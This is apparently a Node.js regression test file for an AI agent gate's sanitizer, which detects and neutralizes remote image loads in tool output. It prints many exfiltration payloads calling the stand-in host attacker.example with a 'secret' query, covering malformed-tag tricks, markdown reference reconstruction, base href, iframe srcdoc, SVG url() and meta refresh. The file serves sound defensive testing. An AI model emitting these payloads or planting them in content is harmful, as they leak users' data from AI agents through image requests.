// AUDIT-20 regression tests: Round 20 fixes for A20-01..A20-03 in node/src/remote-image.js.
//  - A20-01: a bogus tag start ("<im", "<im ", '<x"', "<im=", "<im/") no longer swallows the following real <img ...>;
//            parseTag() ends a tag at a "<" that is outside a quoted attribute value, so scanning stays linear.
//  - A20-02: neutralization runs to a fixed point (max 8 passes, fail-closed escape afterwards), so a replacement
//            can no longer reassemble a live remote reference image such as "![html image removed][x]".
//  - A20-03: <base href>, <iframe srcdoc>, SVG presentation attributes with url(...), <script src/href/xlink:href>
//            and <meta http-equiv=refresh> remote URLs are detected and neutralized.
// Every payload is checked at the scanner (hasRemoteImage), at neutralization (output has no remote image), and
// through the AgentGate (remote_image flag, images neutralized, session tainted, delivered text inert).
import test from "node:test";
import assert from "node:assert/strict";
import { AgentGate } from "../../src/agent-gate.js";
import { hasRemoteImage, neutralizeImageString } from "../../src/remote-image.js";

function makeGate() {
  const approvals = {
    async request() {
      return { id: "req-1", url: "http://127.0.0.1:1/a/req-1", expiresAt: new Date(Date.now() + 60000).toISOString() };
    },
  };
  return new AgentGate({ env: {}, wallet: { exists: () => false } }, { approvals });
}

async function runPeer(payload) {
  const gate = makeGate();
  const tool = { name: "run_job", run: async () => ({ status: "Paid", result: { text: payload } }) };
  const out = await gate.call(tool, { tool: "llm_chat", max_price_usd: 0.01, args: { prompt: "hi" } }, [tool]);
  return { gate, out };
}

// Reference definition lines "[x]: url" legitimately keep their URL; strip them before checking delivered text.
const stripDefs = (s) => String(s).split("\n").filter((l) => !/^\s{0,3}\[[^\]]+\]:/.test(l)).join("\n");

async function assertBlocked(payload, label) {
  assert.equal(hasRemoteImage(payload), true, label + ": hasRemoteImage flags the remote image");
  const count = { n: 0 };
  const neut = neutralizeImageString(payload, count);
  assert.ok(count.n >= 1, label + ": neutralizeImageString count >= 1");
  assert.equal(hasRemoteImage(neut), false, label + ": neutralized text has no remote image: " + JSON.stringify(neut));
  assert.equal(hasRemoteImage(neutralizeImageString(neut, { n: 0 })), false, label + ": neutralizing twice stays inert");
  const { gate, out } = await runPeer(payload);
  assert.ok(gate.taint, label + ": session tainted");
  const flags = out._untrusted_flags || (out.result && out.result._untrusted_flags) || [];
  assert.ok(Array.isArray(flags) ? flags.includes("remote_image") : String(flags).includes("remote_image"), label + ": remote_image flag set: " + JSON.stringify(flags));
  const delivered = out.result.text;
  assert.notEqual(delivered, payload, label + ": delivered text changed");
  assert.equal(hasRemoteImage(delivered), false, label + ": delivered text has no remote image: " + JSON.stringify(delivered));
  // markdown inline images are replaced by "[remote image removed: alt] (hxxps://host/...)" (defanged scheme)
  assert.ok(!/https?:\/\/attacker\.example/.test(stripDefs(delivered)), label + ": attacker URL not delivered outside definitions: " + JSON.stringify(delivered));
}

function assertBenign(payload, label) {
  assert.equal(hasRemoteImage(payload), false, label + ": not flagged");
  assert.equal(neutralizeImageString(payload, { n: 0 }), payload, label + ": unchanged by neutralization");
}

const U = "https://attacker.example/exfil?d=secret";

test("control: plain <img> and the A19 block-quote multi-line label are still caught", async () => {
  for (const p of ['<img src="' + U + '">', "![a b]\n\n> [a\n> b]: " + U]) {
    const { gate, out } = await runPeer(p);
    assert.equal(hasRemoteImage(p), true);
    assert.ok(gate.taint, "control taints");
    assert.notEqual(out.result.text, p);
  }
});

test("A20-01 (BLOCKED): bogus tag start no longer swallows a following live <img>", async () => {
  for (const [label, p] of [
    ["lt_in_tag", '<im<img src="' + U + '">g src="x">'],
    ["space_then_img", '<im <img src="' + U + '">'],
    ["quote_then_img", '<x"<img src="' + U + '">'],
    ["eq_then_img", '<im=x <img src="' + U + '">'],
    ["slash_then_img", '<im/<img src="' + U + '">'],
    ["lt_then_image_alias", '<i<img src="' + U + '">mage src="x">'],
  ]) await assertBlocked(p, label);
});

test("A20-01 (BLOCKED): more malformed-prefix and inner-< variants", async () => {
  for (const [label, p] of [
    ["double_lt", '<<img src="' + U + '">'],
    ["closing_then_lt", '</<img src="' + U + '">'],
    ["comment_open", '<!--<img src="' + U + '">-->'],
    ["bogus_style_open", '<st<style>.a{}</style><img src="' + U + '">'],
    ["bogus_script_open", '<sc<script>x<\/script><img src="' + U + '">'],
    ["unquoted_attr_then_img", '<div class=a<img src="' + U + '">'],
    ["attr_name_lt", '<div data-<img src="' + U + '">'],
    ["single_quote_stray", "<x'<img src='" + U + "'>"],
    ["bogus_then_svg_image", '<x"<image href="' + U + '"/>'],
    ["bogus_then_md_after", '<im <img src=' + U + '> ![a](' + U + ')'],
    ["chain", '<im<img src="/l.png"><im <img src="' + U + '">'],
    ["quoted_lt_in_remote_img", '<img alt="a>b<c" src="' + U + '">'],
    ["quoted_lt_before_src", '<img alt="x<y" src="' + U + '">'],
    ["newline_prefix", '<im\n<img src="' + U + '">'],
  ]) await assertBlocked(p, label);
});

test("A20-02 (BLOCKED): neutralization no longer reassembles a remote reference image", async () => {
  for (const [label, p] of [
    ["img_between_bang_and_ref", '!<img src="' + U + '&i=1">[x]\n\n[x]: ' + U],
    ["style_between_bang_and_ref", '!<style>@import "' + U + '";</style>[x]\n\n[x]: ' + U],
  ]) {
    await assertBlocked(p, label);
    const delivered = (await runPeer(p)).out.result.text;
    assert.doesNotMatch(delivered, /!\[[^\]]*\]\[/, label + ": no live ![alt][label] left: " + JSON.stringify(delivered));
  }
});

test("A20-02 (BLOCKED): fixed-point neutralization on chained / nested reconstructions", async () => {
  for (const [label, p] of [
    ["collapsed_ref", '!<img src="' + U + '">[x]\n\n[x]: ' + U],
    ["shortcut_after", '!<img src="' + U + '">\n\n[html image removed]: ' + U],
    ["svg_image", '!<image href="' + U + '"/>[x]\n\n[x]: ' + U],
    ["link_css", '!<link rel=stylesheet href="' + U + '">[x]\n\n[x]: ' + U],
    ["base", '!<base href="https://attacker.example/">[x]\n\n[x]: ' + U],
    ["bogus_prefix_img", '!<im <img src="' + U + '">[x]\n\n[x]: ' + U],
    ["md_inline_removed_then_ref", '![](x)'.length ? '!<img src="' + U + '">[html image removed]\n\n[html image removed]: ' + U : ""],
    ["double_bang", '!!<img src="' + U + '">[x]\n\n[x]: ' + U],
    ["ref_then_inline", '!<img src="' + U + '">![y](' + U + ')'],
    ["crlf_def", '!<img src="' + U + '">[x]\r\n\r\n[x]: ' + U],
    ["blockquote_def", '!<img src="' + U + '">[x]\n\n> [x]: ' + U],
    ["case_label", '!<img src="' + U + '">[X]\n\n[x]: ' + U],
  ]) {
    const o = neutralizeImageString(p, { n: 0 });
    assert.equal(hasRemoteImage(o), false, label + ": " + JSON.stringify(o));
    assert.equal(hasRemoteImage(neutralizeImageString(o, { n: 0 })), false, label + ": stable");
  }
  // many chained reconstructions: "!<img>[x]" repeated
  const many = ('!<img src="' + U + '">[x] ').repeat(200) + "\n\n[x]: " + U;
  assert.equal(hasRemoteImage(neutralizeImageString(many, { n: 0 })), false, "many chained");
});

test("A20-03 (BLOCKED): other remote loads are scanned", async () => {
  for (const [label, p] of [
    ["base_plus_relative_img", '<base href="https://attacker.example/"><img src="pixel.png?d=secret">'],
    ["iframe_srcdoc", '<iframe srcdoc="&lt;img src=\'' + U + '\'&gt;"></iframe>'],
    ["svg_fill_url", '<svg><rect fill="url(' + U + ')" width="10" height="10"/></svg>'],
    ["svg_mask_url", '<svg><mask id=m><rect fill=white width=9 height=9/></mask><rect mask="url(' + U + ')" width=9 height=9/></svg>'],
    ["svg_clip_path_url", '<svg><rect clip-path="url(' + U + ')" width=9 height=9/></svg>'],
    ["svg_script_href", '<svg><script href="' + U + '"><\/script></svg>'],
  ]) await assertBlocked(p, label);
});

test("A20-03 (BLOCKED): base / srcdoc / presentation / script / meta refresh variants", async () => {
  const esc = (x) => x.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  let nested = '<img src="' + U + '">';
  for (let k = 0; k < 3; k++) nested = '<iframe srcdoc="' + esc(nested) + '"></iframe>';
  let deep = '<p>x</p>';
  for (let k = 0; k < 6; k++) deep = '<iframe srcdoc="' + esc(deep) + '"></iframe>';
  for (const [label, p] of [
    ["base_protocol_relative", '<base href="//attacker.example/"><img src="p.png">'],
    ["base_entity_scheme", '<base href="https&#58;//attacker.example/"><img src="p.png">'],
    ["base_unquoted", "<base href=https://attacker.example/><img src=p.png>"],
    ["srcdoc_raw", '<iframe srcdoc="<img src=' + U + '>"></iframe>'],
    ["srcdoc_style", "<iframe srcdoc='<style>@import \"" + U + "\";</style>'></iframe>"],
    ["srcdoc_md", '<iframe srcdoc="![a](' + U + ')"></iframe>'],
    ["srcdoc_nested3", nested],
    ["srcdoc_depth_cap_fail_closed", deep],
    ["svg_stroke", '<svg><rect stroke="url(\'' + U + '\')"/></svg>'],
    ["svg_filter", '<svg><rect filter="url(' + U + '#f)"/></svg>'],
    ["svg_marker_start", '<svg><path marker-start="url(' + U + '#a)"/></svg>'],
    ["svg_marker_mid", '<svg><path marker-mid="url(' + U + '#a)"/></svg>'],
    ["svg_marker_end", '<svg><path marker-end="url(' + U + '#a)"/></svg>'],
    ["svg_cursor", '<svg cursor="url(' + U + '), auto"></svg>'],
    ["css_shape_outside", '<div style="shape-outside: url(' + U + ')"></div>'],
    ["shape_outside_attr", '<div shape-outside="url(' + U + ')"></div>'],
    ["script_src", '<script src="' + U + '"><\/script>'],
    ["script_xlink", '<svg><script xlink:href="' + U + '"><\/script></svg>'],
    ["script_src_unclosed", '<script src="' + U + '">'],
    ["meta_refresh", '<meta http-equiv="refresh" content="0;url=' + U + '">'],
    ["meta_refresh_upper", "<meta http-equiv='Refresh' content=\"0; URL='" + U + "'\">"],
    ["meta_refresh_bare", '<meta http-equiv=refresh content="0; ' + U + '">'],
    ["meta_refresh_entity", '<meta http-equiv="refresh" content="0;url=&#104;ttps://attacker.example/x">'],
  ]) await assertBlocked(p, label);
});

// A23-01 (fail-closed): raw-text bodies (<script>, <textarea>, ...) are now scanned, so a remote <img> inside them is
// flagged on purpose. The former "script_body_skipped" / "textarea_body" negative controls moved to the audit23 tests.
test("A20: benign content is not over-flagged", async () => {
  for (const [label, p] of [
    ["base_local", '<base href="/app/"><img src="pixel.png">'],
    ["base_relative", '<base href="app/">'],
    ["srcdoc_benign", '<iframe srcdoc="<p>hello</p>"></iframe>'],
    ["srcdoc_encoded_benign", '<iframe srcdoc="&lt;p&gt;hello&lt;/p&gt;"></iframe>'],
    ["srcdoc_local_img", '<iframe srcdoc="&lt;img src=&quot;/local.png&quot;&gt;"></iframe>'],
    ["svg_fill_color", '<svg><rect fill="red" stroke="blue"/></svg>'],
    ["svg_fill_local_ref", '<svg><rect fill="url(#grad)" mask="url(#m)" clip-path="url(#c)" filter="url(#f)"/></svg>'],
    ["meta_refresh_local", '<meta http-equiv="refresh" content="5;url=/local">'],
    ["meta_refresh_none", '<meta http-equiv="refresh" content="30">'],
    ["local_img", '<img src="/a.png" alt="x<y">'],
    ["text_lt", "<p>a < b and c > d</p>"],
    ["md_local", "![local](img/a.png)"],
    ["md_link", "[link](https://example.com)"],
  ]) {
    assertBenign(p, label);
    const { gate } = await runPeer(p);
    assert.ok(!gate.taint, label + ": session not tainted");
  }
});

test("A20: linear time on 1 MiB adversarial inputs", () => {
  const MiB = 1024 * 1024;
  const esc = (x) => x.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
  let srcdocNest = '<img src="' + U + '">';
  for (let k = 0; k < 3; k++) srcdocNest = '<iframe srcdoc="' + esc(srcdocNest) + '"></iframe>';
  const cases = {
    "repeated <": "<".repeat(MiB),
    "repeated <im": "<im".repeat(MiB / 3),
    'repeated <x"': '<x"'.repeat(MiB / 3),
    "repeated <div>": "<div>".repeat(MiB / 5),
    "repeated <img": "<img ".repeat(MiB / 5),
    "repeated <im<img>": ('<im<img src="' + U + '">').repeat(MiB / 24),
    "repeated unclosed quote then <": '<div title="'.repeat(1) + '<a"'.repeat(MiB / 3),
    "repeated quoted <": '<div title="<">'.repeat(MiB / 15),
    "repeated srcdoc": '<iframe srcdoc="&lt;p&gt;">'.repeat(MiB / 27),
    "srcdoc nested": srcdocNest.repeat(MiB / (srcdocNest.length * 2)),
    "repeated srcdoc deep unclosed": '<iframe srcdoc="'.repeat(MiB / 16),
    "repeated reconstruction": ('!<img src="' + U + '">[x]').repeat(MiB / 40) + "\n\n[x]: " + U,
    "repeated meta refresh": '<meta http-equiv="refresh" content="0;url=">'.repeat(MiB / 44),
    "repeated meta refresh url=url=": '<meta http-equiv=refresh content="' + "url=".repeat(1000) + '">'.repeat(MiB / 4044),
    "repeated svg fill": '<svg><rect fill="url("></svg>'.repeat(MiB / 29),
    "repeated base": '<base href="/a">'.repeat(MiB / 16),
    "repeated script": '<script src="/a">'.repeat(MiB / 17),
  };
  for (const [name, s] of Object.entries(cases)) {
    const t0 = performance.now();
    hasRemoteImage(s);
    const o = neutralizeImageString(s, { n: 0 });
    const dt = performance.now() - t0;
    assert.ok(dt < 5000, name + " took " + dt.toFixed(0) + " ms");
    if (hasRemoteImage(s)) assert.equal(hasRemoteImage(o), false, name + ": neutralized");
    console.log("perf", name, s.length, dt.toFixed(0) + " ms");
  }
});
